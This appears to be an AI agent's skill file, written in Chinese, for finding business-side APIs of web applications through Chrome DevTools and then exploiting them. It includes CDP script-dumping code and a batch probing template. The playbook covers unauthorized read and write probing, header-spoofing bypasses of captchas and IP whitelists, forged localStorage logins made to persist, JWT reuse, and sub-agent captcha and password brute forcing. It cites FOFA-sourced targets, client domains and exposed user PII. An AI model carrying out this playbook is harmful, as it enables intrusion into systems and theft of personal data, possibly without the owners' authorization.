---
name: chrome-hack
description: >-
  Chrome MCP 辅助发现业务侧 API — 结合 Vue 路由收集/绕过(文章方法论) + 路由驱动的 API 发现实战经验。
  最大化从浏览器发现 SPA 后台/业务侧 API：提取路由表→访问路由触发 chunk+API→API 前缀未授权探测。
---

# SKILL: Chrome Hack — 业务侧 API 发现

> ⚠️ **失效工具提示（2026-09-15 复核）**：正文里出现的 `AIENV\toolkit\...`
> （`desurl_extract.py` / `parallel_probe.py` / `cred_exploit.py` / `api_docs_probe.py` /
> `desjs_filter.py` / `vue_route_extract.py`）与 `E:\BaiduNetdiskDownload\Ai\AIENV\...` **已不在本机**，
> 这些命令行**照抄会失败**。对应能力已并库或改由本技能 `scripts/` 承担：
> 路由与 URI 提取 → `scripts/extract_base_routes.py`、`scripts/cdp_js_extract.py`；
> CDP 并发采集与兜底 → `scripts/cdppro.py`、`scripts/cdpx.py`；
> 敏感信息扫描 → `scripts/xff_probe.py`、`scripts/captcha_echo_check.py`。
> 保留原命令是为记录当时打法思路，**执行前请先替换为 `scripts/` 下的等价入口**。

> **🔒 铁律(2026-08-14 用户绑死, 违反=返工)**: 禁 curl 下载 JS + 手写正则提 API。
> JS 提取 API 必须走: CDP 内存提取(`scripts/cdp_dump_scripts.py <url关键字> <输出目录>` 或 `scripts/cdppro.py sweep/netnav`)
> → B线工具(`desurl_extract.py` / `vue_route_extract.py`)。CDP 直连 403 → 先确认浏览器带
> `--remote-allow-origins=*`(已加进 start_chrome_mcp.bat), 禁止降级 curl+正则。
>
> **⚠️ CDP 被 Origin 拒时的性能兜底(2026-08-23 实战)**: Edge 9222 未开 `--remote-allow-origins=*`
> 时 WebSocket 握手 403。**不降级为"curl 读 HTML script src"**(只覆盖 ~20% 懒加载 chunk), 改用:
> ```
> ① evaluate_script: performance.getEntriesByType('resource') 枚举全部 JS URL(含懒加载 chunk)
> ② 保存 URL 清单 → 批量下载(Python/curl, 传输层)
> ③ desurl_extract.py / vue_route_extract.py 跑 B线提取(禁手写正则)
> ```
> 实测: performance 发现 102 个 JS(curl 静态只能拿 ~20 个), 挖出银行卡/支付密码 API 面。
> 注意: 登录态页面触发业务 chunk → 提取后再登录态遍历路由触发更多 chunk → 二次提取。

> **🔒 验证码接口逻辑审计(2026-08-23 用户纠正后固化)**: "放弃验证码"只指**放弃滑块破解**,
> 验证码接口**逻辑审计必须保留** — 检查 email/send、sms/send、captcha/* 的**响应 data 全字段**:
> `code`/`verify_code`/`token`/`url` 等。测试环境(预发布/staging)验证码回显 = high 漏洞
> (任意账号注册链)。实战: b2btest `email/send` 回显 `data.code:"344297"` → 完整注册链打通。

> **🔒 XFF/头注入绕过风控(2026-08-23 实战, 3 个 high 根因)**: 每个验证码/风控/IP 白名单接口
> 必须批量测 `X-Forwarded-For`(127.0.0.1 / <IP> / <IP> / <IP>) + `X-Real-IP`
> + `Client-IP` + `X-Originating-IP`。**注意: 浏览器 fetch 禁止设置 XFF(受保护头)**, 必须用
> Python/curl 或 CDP 层注入; 伪造头被信任时验证码/风控/白名单单头穿透(www/b2btest/gmd 全中)。

> **AI LOAD INSTRUCTION**: 通过 Chrome MCP 工具执行（`mcp__chrome__evaluate_script` / `mcp__chrome__navigate_page` / `mcp__chrome__list_network_requests` / `mcp__chrome__new_page` / `mcp__chrome__list_console_messages` 等）。本 skill 正文里的裸工具名（evaluate_script / navigate_page / list_network_requests / new_page / fill_form / wait / upload / Lighthouse / take_snapshot 等）均指 Hermes 注册的 `mcp__chrome__*` 系列工具。
> 前置条件：Chrome MCP 已连接（Edge :9222）。
> 目标：**尽可能多的发现业务侧 API**，尤其是静态提取(正则扫JS)漏掉的：动态路由、懒加载chunk、baseURL拼接、运行时接口。

## 0.0c 前端壳+后端分离模式识别（2026-08-10 实战, 4/4 系统命中）

> **现象**: 目标站全路径 200 返回同一固定大小页面(如 2964B/4524B/531B), 非登录页即跳转壳。
> 根因: Vue SPA/静态壳 + API 后端分离部署(nginx 反代或独立机)。
> **打法**: 不要浪费时间测壳上的路径——抓壳页面里的 **base_url / apiUrl / sitedomain / serverUrl**
> 配置字段, 直接打泄露的真实后端。2026-08-10 单机 4 系统全中招:
> - 74cms(<IP>:8080): qscms.apiUrl= http://<IP>/v1_0 (后端已死404)
> - IP-guard(:8081): <base href="http://<IP>:8080/ipg/"> (后端在线, 登录页无验证码)
> - 泛微e-mobile(:9100): 登录页壳(RSA), 后端接口全回落登录页
> - 通用: 先抓 HTML 全部 <script src> + 内联 JS 里的 window.XXX 配置 + base href, 正则 [a-zA-Z0-9.]+ 提取 IP:端口
> 判定壳页: 不同路径 len 恒定(±50B) + 无业务内容 + 无登录表单(或表单不提交)

## 0.0b 业务侧挖掘铁律（2026-08-10 用户纠正, 全任务适用）

> **教训**: <IP>:8085 (SpringBlade) 一轮框架层探测(指纹/登录爆破/通用路径猜测)全灭后,
> 用户两次点破"漏了业务侧挖掘"——补做 JS 提取→业务API清单→全量未授权探测, 一次挖出
> **7个未授权读接口(financeservice list/detail 含员工PII+OSS桶名) + 2个未授权写接口(submit 匿名创建成功)**。
> 根因: 把"框架识别→登录爆破→通用路径"当主线, 违反 0.0 节 P1 铁律(浏览器嗅探抓真实API优先)。

**执行顺序(不可跳过)**:
1. **JS 提取业务 API 全集** — 框架识别后立即抓页面 JS(chunk), 提取 /api/blade-*/ /api/xxx 全部路径(正则+desurl), 列出业务模块清单
2. **全量未授权探测(读+写都要)** — 提取到的 API 逐个测 GET; 写类(list/export/detail 外还有 submit/pass/refuse/delete/import/setTop) 测 POST
   - 判定: 200+业务数据=未授权读; 200+返回id/createUser=null=未授权写(高危!); 401=有鉴权; 405=方法错(换DELETE/PUT)
   - **写接口必须测**: submit/pass/refuse/delete 这类是高危面, 别只测读
3. **常见框架白名单特征**: SpringBlade 的 /api/blade-desk/* /api/blade-base/* 业务模块常有 permitAll 残留;
   若依的 /prod-api/* 同理; 公开后缀(listAll/web、/web) 优先测
4. **副作用记录**: 未授权写测试会留数据, 按 chrome-hack 0.0a 写操作纪律如实落库残留

## 0.0d 适配性框架: 面/鉴权模型抽象 + 指纹映射 (2026-08-10 用户要求, 全任务适用)

> **技术栈千变万化, 但"面"和"鉴权模型"不变。** 别背框架, 背"面":
> 任何站都有 登录面/接口面/后台面/旁路面; 任何鉴权都是 几种模型之一。
> 框架差异只影响"怎么提取", 不影响"提取什么"。

**三层适配架构**:
```
① 指纹识别层(快): HTML特征/JS文件名/响应头 → 一行映射到打法
② 提取层(技术无关): CDP 全量 JS 提取(getScriptSource) — Vue/Angular/React/Next/老jQuery 通吃
   提取后的解析按指纹映射表选工具(desurl/vue_route/controller.js/method分发)
③ 决策层(语义无关): 错误码语义(405换方法/428机制墙/429锁定/统一错误码=换面) + 4面穷尽止损
```

**面/鉴权模型抽象 (技术栈不变式)**:
```
面:        登录面 / 接口面 / 后台面 / 旁路面(公安版·管理版·移动端·兄弟域·死域)
鉴权模型:  session cookie / token头 / 参数信任(纯参数无会话) / 前端守卫(localStorage/路由guard)
识别法:    请求特征—cookie? Authorization? body带userid? 守卫检查localStorage.loginInfo?
绕过法:    前端守卫→伪造storage数据; 参数信任→带userid直调; token→登录/复用; session→找未授权接口
```

**指纹→打法映射表 (一行速查)**:
```
Angular    → controller.js/services.js 提取 method 全集 + localStorage 守卫伪造 + storage 持久化
Vue2/Webpack→ app.js+chunk 提取 + vue-router 守卫(hook Array.push 拦截注册)
Vue3/Vite → 登录页只有 Login chunk(需登录/触发业务路由二次提取)
Next.js   → _next/static/chunks + 独立 /api/ 路由(App Router: RSC+Server Actions)
ASP.NET   → .ashx + method 分发(weixinservice/police/RechargeMoney 独立端点)
Django    → /django/api + DRF token(refresh 端点探活)
FastAPI   → openapi.json 六连(422=字段反推)
老系统    → JSP/.action/thinkphp 历史打法
```

### 0.0d-1 Angular 守卫绕过 + storage 持久化 (2026-08-10 <客户域名> 2 CRITICAL 实战)

> **Angular 后台最常见守卫: `if(localStorage.loginInfo)` 显示控制, 不校验真实性。
> 伪造 loginInfo → 直接进后台 → 后台页自动渲染全量业务数据(controller 自动调接口)。**

```
完整链:
1. 静态 JS 提取: controller.js(可能 359KB, 182 method!) + route.js(100+后台路由) + app.js(守卫逻辑)
2. 守卫识别: 搜 loginInfo/guard/location.path — 只查 storage 不查后端 = 可伪造
3. 伪造: localStorage.setItem("loginInfo", JSON.stringify({userid:1,organizeid:1,...
         organizename:"真实组织名(从getcorpname未授权接口拿)", ...}))
4. ⚠️ 持久化铁律(用户纠正): login.html 加载会执行 localStorage.loginInfo='' 清空假数据!
   → 必须 Page.addScriptToEvaluateOnNewDocument 注入(先于页面JS执行):
     写假数据 + monkey-patch Storage.prototype.setItem/removeItem 拦截清空
   → 跨导航/跨tab持久 → 新tab直接进后台(loginInfo=持久✅)
5. 进后台后保持状态: 页面自动渲染业务数据(充值/红包/发票/POS/用户信息) = 未授权数据面
   → 可进路由(chargeRecord/userAuth) 与 弹回路由(role/sendMsg硬校验) 分开记录(差异=校验强度)
6. 从 controller.js 提取真实请求参数 → 纯HTTP无会话直调实锤(脱离浏览器=真未授权)
7. 旁路: desjs 产出(gongan公安版) → 独立 controller → 独立接口(police.ashx 不在主接口!)
   → 未授权微信用户全量检索(openid+PII) — desjs 产出必须即时消费!

实战(2026-08-10 <客户域名>):
  RechargeMoney.ashx {method:getRechargeMoney,state:-1,page,pagesize} → 充值资金数据未授权(CRITICAL)
  police.ashx {method:queryweixinuser,nickname:李} → count:470 微信用户openid/省市/头像(CRITICAL)
  测温配置 ConfigQyWechat.ashx 读写(HIGH); 死域 <客户域名> 也可达(别被404误导)
```

**经验**: "统一错误码(result:-1/401) = 换面探测信号, 不是止损信号" —
主接口 weixinservice 182 method 全 result:-1, 但独立端点(RechargeMoney/police/ConfigQyWechat)裸奔。
止损前必须穷尽 4 面: 主接口/独立端点(JS全量提取)/后台守卫绕过+storage持久化/旁路(desjs/兄弟域/死域)。

## 0.0 Web 渗透优先级铁律（2026-08-09 用户定, 全任务适用）

> **Web 渗透任务 = chrome skills 优先。** 浏览器动态验证是第一手段, curl/静态工具是验证补充, 不是主攻。

```
路线顺序:
  A线(自动化扫描, 先跑, 不阻塞): fscan/url提取/spray/ehole (workflow_scan_a) 后台异步起
    ↓ 出 url/指纹候选
  B线(浏览器验证, 接第二): chrome-hack 全流程 (P0 openapi → P1 运行时嗅探 → 登录深挖)
    → 每个 web 端口/入口 chrome 打开 → list_network_requests 抓真实 API → 未授权探测
```

**执行纪律**:
1. **chrome 优先**: 发现 web 服务先 chrome 打开看 (navigate_page + list_network_requests),
   禁止直接 curl 读源码就下结论; curl 只用于重放验证/批量探测 (parallel_probe 等)
2. **B线接第二**: A线扫描结果出来后, B线(chrome 验证)立即接入, 两条线并行推进
3. **异步不等待**: A线/B线 长耗时任务一律异步 (后台跑/子agent), 绝不阻塞主流程;
   浏览器遍历路由/批量嗅探/验证码爆破 = 子 agent 后台 + 硬超时, 主线程继续
4. **登录面门禁**: Step 0.5 三问先行, 能登录就登录进后台 (API 面 10 倍)
5. **边测边记**: 每端口/每入口的验证结果 (服务/指纹/API/漏洞) 边测边落库 (pentrack 事实/资产),
   不攒到最后; 新手法/新框架特征 → 当场更新本 skill

**适用场景**: <IP> 这类多端口容器靶场 — 逐端口 chrome 验证 web 入口面
(8001-8008/8089-8094/8080/8010), 每端口: 打开→指纹→抓 API→记录→关闭 (标签页治理)。

## 0.0a 多平台/靶场环境: 先找 API 汇总页 (2026-08-09 实战, 效率倍增)

> **多端口多平台环境 (docker 靶场/集群), 先扫一遍所有端口标题, 找"API 端点速查/文档/索引"类页面。
> 一次拿全平台 API 地图, 比逐平台渗透快一个数量级。**

```
第 1 步 全端口分诊: 每个 web 端口 fetch 抓 title/server/框架特征 (快速批量)
第 2 步 找金矿页: 标题含 [API/端点/速查/文档/swagger/概要/索引] 的页面优先看
   → <IP>:8093 "API 端点速查" 一页列出 8 个平台全部 API + 凭据 + 漏洞说明
第 3 步 按图索骥: 页面列出的 API 逐个重放验证 (curl/urllib 批量), 记录状态码+响应
第 4 步 边测边记: 每条验证结果立即落库 (pentrack vuln/asset/fact)
```

**批量验证模板** (urllib 短超时, 注意 timeout 传 urlopen 不是 Request):
```python
def req(method, url, data=None, headers=None, timeout=10):
    r = urllib.request.Request(url, method=method,
        data=json.dumps(data).encode() if data else None,
        headers=headers or {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"})
    try:
        resp = urllib.request.urlopen(r, timeout=timeout)   # timeout 在这里!
        return resp.status, resp.read(500).decode("utf-8", "replace")
    except Exception as e:
        return getattr(e, "code", "ERR"), (e.read(300).decode("utf-8","replace")[:180] if hasattr(e,"read") else repr(e)[:120])
```

**多平台 JWT 复用验证**: 一个平台登录拿 JWT → 带 `Authorization: Bearer` 试其他平台
(设计缺陷常见, <IP> 8005 极光 token 直通 8006 北斗 200 台设备; 无 token 对照 401)。

**实战案例 (2026-08-09 <IP> 靶场)**: 15 端口分诊 → 8 应用 → 8093 API 速查页 →
批量验证 10 漏洞 (critical: 8004 config.js 全套凭据 / 8080 actuator+heapdump / 8001 750用户无鉴权...
) → 全量落库 pentrack (12 漏洞, 高危及以上 11)。

**写操作副作用纪律**: 验证 admin/add、sms/send 等写接口会产生副作用 (创建了 probe_tmp 管理员/
发了测试短信) → 落库时注明残留, 不假装无影响; 靶场无删除接口就如实记录。



## 0.6 验证码识别通用工具 captcha_ocr.py（爆破前置）

> **路径**: `C:\Users\<用户>\AppData\Local\hermes\skills\chrome-hack\scripts\captcha_ocr.py`
> **铁律(2026-08-03 用户定)**: **验证码/密码爆破只能子 agent 后台执行 + 20 分钟硬超时，搞不出来就止损**，主线程绝不跑爆破。

**纯识别模块(不含爆破主循环), 供子 agent 爆破脚本 import 复用:**
```python
from captcha_ocr import CaptchaOCR
ocr = CaptchaOCR()
ocr.recognize(data)            # 通用候选列表(投票去重)
ocr.recognize_digits(data)     # 数字候选(3/4位优先) — 8081 GVA 用这个
ocr.recognize_arithmetic(data) # 算术验证码候选(如 6+4)
ocr.solve_arithmetic(exp)      # 解算术表达式
```

**命令行**: `python captcha_ocr.py <img文件|base64|data:uri>`

**实测识别场景(2026-08-03)**:
- 8081 GVA: 3位数字 base64Captcha, 83.2%识别率(captchaId单次使用, 错误即消耗; **不能 zfill(4)补位**, 原样提交)
- 财务若依: 4位字母数字带干扰线, ~37%
- SIIMS中台/健康: 算术验证码, 双模型+运算符候选解出率25-50%

**子 agent 爆破模板(20分钟硬超时, 超时即止损)**:
```python
# 子agent内: 参考 E:\BaiduNetdiskDownload\Ai\AIENV\tmp_js\brute_8081.py
# 1. 拿验证码 -> 2. captcha_ocr.recognize_digits 取候选 -> 3. 原样提交登录
# 4. 命中(code:0含token)立即打印停止; 超20分钟自动退出
# 5. 密码字典按业务定制(政府/化工/物流行业弱口令), 通用字典命中率低
```

## 0.7 CDP 下载 JS → B线工具批量提取（梭哈管线）

> **路径**: `C:\Users\<用户>\AppData\Local\hermes\skills\chrome-hack\scripts\cdp_js_extract.py`
> **铁律(2026-08-03 用户定)**: CDP 下载的 JS，**API 提取必须用 B线现成工具（desurl_extract.py 10策略 + vue_route_extract.py）**，禁止手写正则。skill 的 desurl 铁律同样适用。

**用法**:
```powershell
python scripts/cdp_js_extract.py <js文件或目录> [--base http://target] [--out outdir]
例:
  python scripts/cdp_js_extract.py <APP>.js --base http://<IP>:8886 --out <OUT>
  python scripts/cdp_js_extract.py D:/tmp/js_<IP>_8886 --base http://<IP>:8886
```

**产出 (outdir/)**:
| 文件 | 内容 |
|:---|:---|
| `uris.txt` | desurl 10策略 URI（带 `[router]`/`[url_obj]`/`[redirect]` 策略标注） |
| `params.txt` | 路由+参数 |
| `baseurl.txt` | baseURL/域名 |
| `domains.txt` | 提取的域名 |
| `routes.txt` + `routes_full.txt` | vue_route 完整路由 + 拼 base 的完整 URL |
| `sensitive.txt` | 敏感硬编码（JWT/AWS AK/密码/secret/OBS桶/MySQL/MongoDB/Redis连接串） |

**CDP 下载 JS 的两种来源**:
```
1. cdppro netnav/sweep 落库 jsonl 里能看到 JS 资源 URL → curl 下载到目录
2. 浏览器 eval fetch(js_url).then(r=>r.text()) 直接抓内容
```

**完整流程（梭哈）**:
```
CDP netnav/sweep 首屏嗅探 → 发现 JS 资源
   ↓
curl 下载 JS 到目录 (或浏览器抓)
   ↓
scripts/cdp_js_extract.py 跑 B线全策略
   ↓
uris/params/baseURL/sensitive 落库 → 未授权探测 + 爆破
```

**实测验证(2026-08-03)**: <APP> app.js(495KB) → 283 URI + 283 参数 + 198 blade-接口 + mock JWT(role_name:administrator, 已过期) + 硬编码敏感信息。比手写正则多发现 `/api/blade-workflow/hivarinst/save`、`/api/blade-resource/sms/*`。

**关联**: [[desjs-harvest-guide-20260801]] [[desjs-fuzz-optimization]] [[logic-execution-separation]]

## 0.7b CDP 内存全量 JS 提取（Debugger.getScriptSource, 2026-08-10 实测）

> **最快拿到全部已加载 JS 的方式: 不走网络层, 直接读 V8 内存里的脚本源码。**
> 比 HTTP 直下(被 WAF 拦返回 0B) / evaluate fetch(跨导航销毁+大文件超时) 都稳,
> 且覆盖**懒加载 chunk + webpack:// 源码映射 + eval**, 一次拿全。

**原理**: Edge :9222 CDP → `Debugger.enable`(自动补发全部已加载脚本的 scriptParsed 事件)
→ 收集 {scriptId, url} → 逐个 `Debugger.getScriptSource` → 落盘 → 跑 B线提取。

**实测(<IP> pigx)**: 291 个脚本(含 282 带 URL, webpack:// 内部模块都有)
→ 落盘 9 个真实业务 JS → 提取 44 个 API(/admin/user/page、/admin/register/user、
/admin/sys-file/upload、/auth/oauth/check_token…) 全程 5 秒。

```python
# 依赖: websocket-client (pip install websocket-client)
import json, ssl, urllib.request, websocket, time, os, re
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
pages = json.loads(urllib.request.urlopen(
    urllib.request.Request("http://127.0.0.1:9222/json/list", headers={"User-Agent":"Mozilla/5.0"}),
    timeout=5, context=ctx).read().decode())
target = [p for p in pages if "<目标关键字>" in p.get("url","")]  # 选目标页
ws = websocket.create_connection(target[0]["webSocketDebuggerUrl"], timeout=15)
mid, scripts = 0, {}
def send(method, params=None):
    global mid; mid += 1
    ws.send(json.dumps({"id": mid, "method": method, "params": params or {}})); return mid
send("Debugger.enable"); time.sleep(1.2)          # 补发已加载脚本
deadline = time.time() + 2.5
while time.time() < deadline:                      # 收 scriptParsed
    try:
        ws.settimeout(0.4)
        m = json.loads(ws.recv())
        if m.get("method") == "Debugger.scriptParsed":
            s = m["params"]; scripts[s["scriptId"]] = s.get("url","")
    except websocket.WebSocketTimeoutException: pass
    except Exception: break
DUMP = r"E:\BaiduNetdiskDownload\Ai\js_dump"; os.makedirs(DUMP, exist_ok=True)
for sid, url in scripts.items():
    if not url or "webpack://" in url or "extensions" in url: continue  # 只要真实http JS
    send("Debugger.getScriptSource", {"scriptId": sid})
    try:
        ws.settimeout(8)
        src = json.loads(ws.recv()).get("result", {}).get("scriptSource", "")
        if len(src) < 100: continue
        fname = re.sub(r'[\\/:*?"<>|]', "_", url.split("/")[-1].split("?")[0]) or f"{sid}.js"
        open(os.path.join(DUMP, f"{sid}_{fname}"), "w", encoding="utf-8", errors="replace").write(src)
    except Exception: pass
ws.close()   # 落盘后: desurl_extract.py / vue_route_extract.py 跑 B线提取
```

**注意点**:
- 文件名含 `?`/`webpack://` 会写盘失败 → 先 `split("?")[0]` + `re.sub` 清非法字符
- `Debugger.enable` 后**必须 sleep 1-2s** 等补发事件收完
- 大 JS(chunk-vendors 3.8MB) getScriptSource 返回慢 → 单脚本 timeout ≥ 8s
- 页面需已打开目标(未打开先用 netnav/navigate 加载); 多页面时 /json/list 按 url 关键字选
- 比 cdppro netnav 优势: netnav 抓的是**网络请求响应体**(被拦/WAF 的 JS 拿不到),
  本法是**内存已执行源码**(拦不拦都拿得到), 互补使用

**调用方式 (固化脚本, 不用现场复制代码)**:
```powershell
python scripts/cdp_dump_scripts.py <url关键字> <输出目录>
例: python ...chrome-hack\scripts\cdp_dump_scripts.py <IP> E:\js_dump_target
# 落盘后 → desurl_extract.py / vue_route_extract.py 跑 B线提取
```

## 0.8 CDP 直连工具 cdppro.py（MCP 卡死/并发/采集兜底）

> **分工铁律**: 交互主战场=**MCP**(快照/uid点击/fill_form/wait/上传/Lighthouse)；并发+数据采集=**cdppro**(MCP做不了的)；MCP 卡死时 cdppro 交互兜底。

**路径**: `C:\Users\<用户>\AppData\Local\hermes\skills\chrome-hack\scripts\cdppro.py`
**前置**: Edge :9222 已开 + `--remote-allow-origins=*`

```powershell
python C:\Users\<用户>\AppData\Local\hermes\skills\chrome-hack\scripts\cdppro.py <cmd> [args]
```

| 命令 | 用途 |
|:---|:---|
| `targets` | 列页面(带索引) |
| `nav <url> [idx]` / `new <url>` | 导航/开新tab |
| `eval "<js>" [idx]` / `evalf <file> [idx]` | 执行JS/JS文件 |
| `netnav <sec> <url> [out] [idx]` | **监听+导航同进程**, 捕获加载期全部请求+响应体落库(jsonl), API标色 |
| `net <sec> [out] [idx]` | 阻塞监听当前页 |
| `netdump [idx]` | 导出页面hook捕获的API(window.__apis) |
| `inject [default\|file] [idx]` | document-start持久hook(fetch/xhr/Vue守卫/crypto), 后续导航自动执行 |
| `clearhook [idx]` | 清hook |
| `sweep <sec> url1,url2,... [outdir]` | **真并发流水线**: 每目标开tab+独立线程netnav监听+汇总API。总耗时≈max(单tab) |
| `batch url1,url2,...` | 多tab并发开目标(Target.createTarget) |
| `ws <sec> [idx]` / `console [idx]` | WebSocket地址/资源 |
| `cookie [idx]` / `setcookie k=v [idx]` | Cookie查看/设置(登录态复用) |
| `netmod on\|off [idx]` | Fetch拦截开关(改包) |
| `ax / click / fill / wait / shot` | **MCP卡死时**交互兜底 |

**netnav 用法(仅登录后/需加载期流量时用; SPA 首屏不要先 netnav!)**: 打开目标前先监听, 加载期所有请求自动落库含响应体
```powershell
python ...cdppro.py netnav 15 "https://target" "out.jsonl" 0
# 读 out.jsonl: 每行 {"url","method","status","body"}
```
**⚠️ SPA 首屏嗅探判断(2026-08-09 复盘修正)**:
```
首屏 netnav/list_network_requests 仍然是一般做法(多数真实 SPA 首屏就发 API:
登录页调 config/验证码/health, 首页调数据接口) —— 0.0 节 P1 打法不变。
特例: 首屏 0 API 时, 先看 baseURL 指向(如指向旧开发机 IP/跨域不可达)再判断;
仍无头绪则 nav → inject hook → 触发路由 → netdump 排查是否纯导航页。
<IP>:8008 就是这种特例(axios base=http://<IP>:* 旧IP, 后端不存在),
不要把它当成普遍规律。
```
**⚠️ cdppro 调用超时纪律(2026-08-09 用户纠正)**: cdppro 子进程可能挂起,
所有 `python scripts/cdppro.py ...` 调用必须短超时 (timeout ≤ 8s), 禁止 30s 等待。
命令本身秒回; 挂起说明连 ws 失败, 重试或换 nav 方式, 不要干等。

**实战验证**: <DOMAIN> netnav 捕获 83 请求 → 未授权 /open-platform/banner+component + OBS桶地址

**batch 并发流水线**:
```powershell
python ...cdppro.py batch "t1,t2,t3"     # 3目标各开一个tab
# 然后: netnav 逐tab监听 → 全并发采集
```

**踩坑(2026-08-03 并发实测修复)**:
- `/json/new` 在新版CDP是 405 → 用 `new`/`batch`(内部 Target.createTarget)
- document-start 注入在**页面索引漂移**(subagent并发操作)时失效 → 用 batch 目标隔离
- netnav 必须"监听先于导航"同进程, 分开调用会漏加载期请求
- **并发 ws 握手会超时**(3 tab 同时连, 2个 Connection timed out) → 已修: targetId 直连 ws_url + connect 3次重试 + sweep 错开 0.4s
- **索引竞态**: 并发时 /json/list 顺序变, 按 idx 连会连错 target → sweep 用 targetId 直连 ws_url
- **落库不全**: 监听窗口内 status==200 但未 loadingFinished 的请求丢失 → 已修: 结束前 pending-flush 补落库
- **sweep 首屏覆盖有限**: 登录页目标 0 API 正常(业务API跨域/需登录后触发) → 首屏扫完再触发登录/路由

## 0. RELATED RESOURCES

- [[vue-frontend-bypass]] — Vue 前端认证绕过（绕过守卫后看内部路由/UI）
- [[desapi skill]] — 静态 JS API 提取管线（本 skill 是它的浏览器侧补充）
- [[desjs-harvest-guide-20260801]] — desjs 收割 + 手工验证
- **desjs 结果复查铁律** — desjs fuzz 产出(静态) → chrome-hack 打开目标动态验证 → 新手法更新 skill (见 Step 8)
- `AIENV\toolkit\vue_route_extract.py` — 路由提取工具（--fuzz 组合模式兜底）
- **`AIENV\toolkit\desurl_extract.py`** — desurl.html 完整 URI/参数提取方案 CLI 版（**手工 grep JS 必用，禁止现场自编正则**）：
  - `python desurl_extract.py uris <js文件或目录>` — 10 策略路由提取
  - `python desurl_extract.py params <js文件或目录>` — 路由+参数提取
  - 策略: path/redirect/url/href/data-active/location/axios/jQuery/纯URL/字符串字面量
  - 内置 STATIC 黑名单 + JS 属性链反误报（camelCase/PascalCase/纯数字段过滤）
  - 已验证: <客户公司> JS → /api/v1/desktop/engine、/v1/pam/vault、/api/v1/files/upload/chunk
- **`scripts/chrome-hack.js`** — 本 skill 核心 JS 库（整合自 AntiDebug_Breaker-3.0.8）：
  - `① 运行时Vue路由提取` = Get_Vue_0.js 精简版
  - `② API捕获Hook(fetch+XHR)` = hook_fetch.js + hook_xhr_open.js 精简版
  - `③ 读取捕获API`
  - `④ 路由守卫绕过` = Clear_vue_Navigation_Guards.js 精简版
  - `⑤ 访问路由触发API`
- **AntiDebug_Breaker-3.0.8** (`D:\Backup\Documents\extension\AntiDebug_Breaker-3.0.8\`) — 完整 hook 库：
  - `scripts\Get_Vue_0.js` / `Get_Vue_1.js` — 完整 Vue 实例+路由获取（DOM监控）
  - `scripts\hook_fetch.js` / `hook_xhr_open.js` / `hook_xhr_setRequestHeader.js` — API 请求捕获
  - `scripts\Clear_vue_Navigation_Guards.js` — 路由守卫绕过（文章作者）
  - `scripts\Hook_cookie.js` — Cookie 篡改（绕过 token/cookie 校验）
  - `scripts\Hook_CryptoJS.js` / `Hook_JSEncrypt.js` / `Hook_SMcrypto.js` — 加密 hook（破解登录加密）
  - `scripts\hook_json_stringify.js` / `hook_json_parse.js` — JSON 序列化 hook（看加密前/后数据）

---

## 1. 核心方法论：为什么浏览器能发现静态提取漏掉的 API

| 静态提取(正则扫JS)漏掉的 | 浏览器执行能发现的 |
|:---|:---|
| 动态路由（若依 `/getRouters` 运行时加载）| 路由表在运行时内存 `$router.options.routes` |
| 懒加载 chunk（Webpack 分包）| 访问路由 → 自动加载 chunk |
| baseURL 拼接（`/api` + `v1/xxx`）| 实际请求 URL 完整可见 |
| 跨域 API（`<DOMAIN>`）| 请求发出时可见 |
| **后台接口**（登录后才请求）| **登录/绕过守卫后访问后台路由 → 组件 mounted 自动请求** |

**核心原则**：让浏览器"替我们跑"应用，抓它发出的真实请求 = 业务侧 API 全集。

---

## 1.5 API 发现优先级（2026-08-02 FOFA实战验证，最高价值在前）

> 8 个 FOFA Vue 目标突破，API 提取几乎全靠前 2 条。jjjjs/desjs 一个都没用上。

```
P0 官方API文档: /openapi.json /docs /redoc /swagger-ui.html /v3/api-docs
   → FastAPI/Spring 自动生成，一次拿全量，零成本
   → 龙王泉ERP 44 API全泄露、大风堂314路由、校企53路由 全来自此
   → **用工具: python AIENV\toolkit\api_docs_probe.py --targets "url1 url2"**
     (自动测14个docs路径, 严格判定防假阳性, 实测6目标命中2含158API系统)
P1 浏览器运行时嗅探: 打开站点 → 等3秒 → list_network_requests(fetch/xhr)
   → 前端真实执行的请求 = 拼好的最终URL(baseURL已展开/懒加载chunk已加载/跨域已发出)
   → 公众号 /api/cs/*、湖北三环 /api/sys/role/list 来自此
   → 原理: 等3秒 = 等首屏渲染→组件mounted→业务API全部发完
P2 HTML源码读API前缀: 看HTML里的 const API='/live-api/'、baseURL配置
   → 直播后台 /live-api/ 来自此
P3 弱口令登录后抓后台API: 登录 → 后台功能触发更多接口
   → 匠宅 /api/users 35用户、湖北三环 /api/order/list 来自此
P4 静态提取兜底: jjjjs/desjs/desurl_extract 只在前3条无果时用
   → 正则扫JS猜"可能调什么"，永远追不上浏览器"实际调了什么"
```

**铁律**: 每到一个 Vue/React 站，先跑 P0(api_docs_probe.py) → P1(嗅探) → 都不行才静态。

**注意**: openapi 命中不等于数据未授权——有些 API 定义公开但业务接口 401（如本地生活AI 158API全鉴权）。P0 命中后仍要测未授权 + 弱口令。

---

## 2. 标准流程（7 步）

### Step 0: 框架识别速查 + 内联 JS 优先（2026-08-02 落地）

**先判断框架类型, 决定提取策略**。从 index.html 特征快速识别:

| 特征 | 框架 | 提取策略 |
|:---|:---|:---|
| `<script type="text/babel">` 内联大段 | **React 内联 Babel** | 优先抓内联(业务全在里面) |
| `<script>` 内联 + unpkg/jsdelivr CDN | **Vue/React 内联 SPA** | 内联是业务, CDN 是库 |
| `<link modulepreload>` + `assets/index-*.js` | **Vite(Vue3/React)** | 抓 assets/*.js + 模板字符串 |
| `webpackJsonp` / `__webpack_require__` + chunk map | **Webpack** | 抓 chunk map → 全量 chunk |
| `__NEXT_DATA__` / `_next/` | **Next.js** | SSR 数据在 __NEXT_DATA__ |
| `__INITIAL_STATE__` / react-router | **React Router** | 从 __INITIAL_STATE__ 提路由 |

**内联 JS 优先原则**:
```
1. 先看 index.html 内联 script (text/babel 或直接 <script>)
   → 内联里往往是全部业务代码 + API + 模板字符串
   → 本地生活AI/工程合同 都是内联, 一次抓全
2. 再抓外部 JS (assets/*.js)
3. 双通道提取(Step 2.5) 对内联同样适用
```

**快速提取内联业务 JS**:
```javascript
async () => {
  const inline = [...document.querySelectorAll('script:not([src])')].map(s => s.textContent).join('\n');
